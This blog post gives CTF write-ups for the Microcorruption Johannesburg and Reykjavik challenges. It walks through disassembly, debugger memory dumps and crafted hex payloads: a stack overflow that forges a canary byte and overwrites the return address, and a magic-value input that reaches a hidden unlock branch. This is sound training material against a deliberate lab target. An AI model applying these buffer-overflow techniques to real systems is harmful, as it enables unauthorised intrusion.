Writeups of some Microcorruption CTF challenges
=================================================
:date: 2022-04-08
:cover: {static}/static/map.png
:summary: Writeups of the challenges
:tags: CTF, assembly, low level
:hide_summary: True

Writeups of some of the `Microcorruption CTF challenges <https://microcorruption.com/>`__.

.. contents::

\


`Johannesburg`_
---------------
Fun fact, this is a city in South Africa. Would never have guessed given the name.

This challenge closely ressembles `Cusco`, but with an extra twist.

Like in the previous challenges, we have a `main` that simply calls the `login` function:

.. code:: assembly

  452c <login>
  452c:  3150 eeff      add	#0xffee, sp
  4530:  f140 e600 1100 mov.b	#0xe6, 0x11(sp)
  4536:  3f40 7c44      mov	#0x447c "Enter the password to continue.", r15
  453a:  b012 f845      call	#0x45f8 <puts>
  453e:  3f40 9c44      mov	#0x449c "Remember: passwords are between 8 and 16 characters.", r15
  4542:  b012 f845      call	#0x45f8 <puts>
  4546:  3e40 3f00      mov	#0x3f, r14
  454a:  3f40 0024      mov	#0x2400, r15
  454e:  b012 e845      call	#0x45e8 <getsn>
  4552:  3e40 0024      mov	#0x2400, r14
  4556:  0f41           mov	sp, r15
  4558:  b012 2446      call	#0x4624 <strcpy>
  455c:  0f41           mov	sp, r15
  455e:  b012 5244      call	#0x4452 <test_password_valid>
  4562:  0f93           tst	r15
  4564:  0524           jz	#0x4570 <login+0x44>
  4566:  b012 4644      call	#0x4446 <unlock_door>
  456a:  3f40 d144      mov	#0x44d1 "Access granted.", r15
  456e:  023c           jmp	#0x4574 <login+0x48>
  4570:  3f40 e144      mov	#0x44e1 "That password is not correct.", r15
  4574:  b012 f845      call	#0x45f8 <puts>
  4578:  f190 e600 1100 cmp.b	#0xe6, 0x11(sp)
  457e:  0624           jeq	#0x458c <login+0x60>
  4580:  3f40 ff44      mov	#0x44ff "Invalid Password Length: password too long.", r15
  4584:  b012 f845      call	#0x45f8 <puts>
  4588:  3040 3c44      br	#0x443c <__stop_progExec__>
  458c:  3150 1200      add	#0x12, sp
  4590:  3041           ret

The new additions are

- a `strcpy` call on `0x4558`
- an extra `br` instruction on `0x4588` that directly terminates the program
- a `cmp.b` instruction that compares byte 11 from the stack pointer to `0xe6`

The winning condition still seems to be to make `r15` non zero after the call to
`test_password_valid` returns. That being said, we still do not have access to
the code that validates the password (provided by an hardware `interrupt` call),
so it seem likely we must `smash the stack` like in `Cusco`.

The buffer overflow vulnerability is still present, as 63 bytes (as opposed to 
the supposedly 16 bytes length maximum mentioned in the challenge) are allocated in
register 14 on `0x4546` as input argument to the `getsn` function that loads our
input.

Using Python, we can craft a simple `pattern` payload to get a better sense of
what we might be able to overflow:

.. code:: python

 >>> print("".join([f"{x}{'Z'*3}" for x in string.ascii_lowercase]))
 >>> 'aZZZbZZZcZZZdZZZeZZZfZZZgZZZhZZZiZZZjZZZkZZZlZZZmZZZnZZZoZZZpZZZqZZZrZZZsZZZtZZZuZZZvZZZwZZZxZZZyZZZzZZZ'

Setting a breakpoint on `0x4562`, we can check to see what happens with `r15` after
we provided this input. Unfortunately it is 0, which means the jump on `0x4564`
will take us to `0x4570`, where we can notice the first interesting thing:

.. code:: assembly

  > r sp+11
     43fd:   5a5a 5a66 5a5a 5a67  ZZZfZZZg
     4405:   5a5a 5a68 5a5a 5a69  ZZZhZZZi
     440d:   5a5a 5a6a 5a5a 5a6b  ZZZjZZZk
     4415:   5a5a 5a6c 5a5a 5a6d  ZZZlZZZm

Reading the 11th byte from the stack pointer, we are actually within our payload,
which overflowed the memory allocated for the frame on the stack. This means
that we can now replace the the 17th offset from our payload (1 byte after `e`)
by `0xe6` to pass the check on `0x4578`. This actually lets us jump to
`0x458c`, where we read one byte after the location we just read, meaning we 
also have control over it. We can finally put the return address to the function
that unlocks the lock right at that offset to complete the challenge:

.. code:: assembly

  4566:  b012 4644      call	#0x4446 <unlock_door>

which is `0x4446`. Minding the endianness, we can craft the following payload:

.. code:: python

  >>> print(bytearray(b"A" * 17 + bytearray.fromhex("e64446")).hex())
  >>> 4141414141414141414141414141414141e64446

And we see the confirmation of success

::
  
  Our operatives are entering the building.
  Go back to the world map to see what new warehouses they find.
  The CPU completed in 6311 cycles.

`Reykjavik`_
------------

At a glance, this challenge is pretty different from the previous ones.
Namely, most of the gathering the user input and validating it logic seems to
happen in a memory location which doesn't belong to a function, essentially
hiding it from us.

.. code:: assembly

  4438 <main>
  4438:  3e40 2045      mov	#0x4520, r14
  443c:  0f4e           mov	r14, r15
  443e:  3e40 f800      mov	#0xf8, r14
  4442:  3f40 0024      mov	#0x2400, r15
  4446:  b012 8644      call	#0x4486 <enc>
  444a:  b012 0024      call	#0x2400
  444e:  0f43           clr	r15

Setting a breakpoint on the `call #0x2400` instruction, we can see that the
"hidden" instructions there:

.. code:: assembly

  > r 2400
     2400:   0b12 0412 0441 2452  .....A$R
     2408:   3150 e0ff 3b40 2045  1P..;@ E
     2410:   073c 1b53 8f11 0f12  .<.S....
     2418:   0312 b012 6424 2152  ....d$!R

Hitting `continue`, we can resume right after having provided an input. Looking
at the stack pointer, we can see where our input is stored in memory (I passed
`abcdefghi`):

.. code:: assembly

  > r sp
     43da:   6162 6364 6566 6768  abcdefgh
     43e2:   6900 0000 0000 0000  i.......
     43ea:   0000 0000 0000 0000  ........
     43f2:   0000 0000 0000 0000  ........

Inspecting the registers, we can notice that `r4` is at `0x43fe`, which is
suspiciously close to the input buffer and might be vulnerable to an overflow.
However we do not know if that's the case since those instructions are hidden
in the aforementioned memory location starting at `0x2400`.

Stepping some more, we can observe the instruction pointer to see what happens
with our input:

.. code:: assembly

  b490 428f dcff
  cmp #0x8f42, -0x24(r4)

`r4-0x24` is rigth at the beginning of our input buffer:

.. code:: assembly

  > r r4-24
     43da:   6162 6364 6566 6768  abcdefgh
     43e2:   6900 0000 0000 0000  i.......
     43ea:   0000 0000 0000 0000  ........
     43f2:   0000 0000 0000 0000  ........

We got our first nugget of information and obviously we would fail the `cmp`
this time. Let's see what happens.

.. code:: assembly

  0520
  jnz $+0xc

Here `$` means the current instruction pointer, so we'd jump to `0x245a`, still
in the hidden intructions. Next instruction increments the stack pointer by 20

.. code:: assembly

  > r sp+20
     43fa:   0000 0000 4e44 3140  ....ND1@
     4402:   0044 1542 5c01 75f3  .D.B\.u.
     440a:   35d0 085a 3f40 7c00  5..Z?@|.
     4412:   0f93 0724 8245 5c01  ...$.E\.

This instruction is also pretty close to our input buffer for that stack frame,
which starts at `0x43da`. Finally the program terminates after we execute a few
more steps.

So far we've learned two things:
1. we can access a whole different branch by passing the `cmp` instruction
2. we might be able to overflow the buffer to reach `0x43fa`

However we still don't know how to win the challenge.

Let's first rerun the program to test hypothesis #2. Reusing the same `pattern`
as before

.. code:: python

  "".join([f"{x}{'Z'*3}" for x in string.ascii_lowercase])

which will fail the `cmp` instruction as well. Reading the memory from the
stack pointer:

.. code:: assembly

  > r sp 50
     43d0:   0100 4424 0200 da43  ..D$...C
     43d8:   1f00 615a 5a5a 625a  ..aZZZbZ
     43e0:   5a5a 635a 5a5a 645a  ZZcZZZdZ
     43e8:   5a5a 655a 5a5a 665a  ZZeZZZfZ
     43f0:   5a5a 675a 5a5a 685a  ZZgZZZhZ
     43f8:   5a00 0000 0000 4e44  Z.....ND
     4400:   3140 0044 1542 5c01  1@.D.B\.
     4408:   75f3 35d0 085a 3f40  u.5..Z?@
     4410:   7c00 0f93 0724 8245  |....$.E
     4418:   5c01 2f83 9f4f 3845  \./..O8E
     4420:   0024 f923 3f40 0001  .$.#?@.

We see that our buffer ends short of `0x43fa`. We can also infer the length of
the input buffer, which is 2 bytes after `h`, so 30. Lets resend our input
but with `0x8f42` (minding the endianness) at the beginning instead,
where `x` is our previous payload

.. code:: python

 >>> print((bytearray.fromhex("428f") + x.encode()).hex())
 >>> '428f615a5a5a625a5a5a635a5a5a645a5a5a655a5a5a665a5a5a675a5a5a685a5a5a695a5a5a6a5a5a5a6b5a5a5a6c5a5a5a6d5a5a5a6e5a5a5a6f5a5a5a705a5a5a715a5a5a725a5a5a735a5a5a745a5a5a755a5a5a765a5a5a775a5a5a785a5a5a795a5a5a7a5a5a5a'

We now access the other hidden branch... and it just unlocks it

::

  Our operatives are entering the building.
  Go back to the world map to see what new warehouses they find.
  The CPU completed in 22714 cycles.

Again, it seems like not being bogged down in the details (e.g. the `enc` function)
pays off.
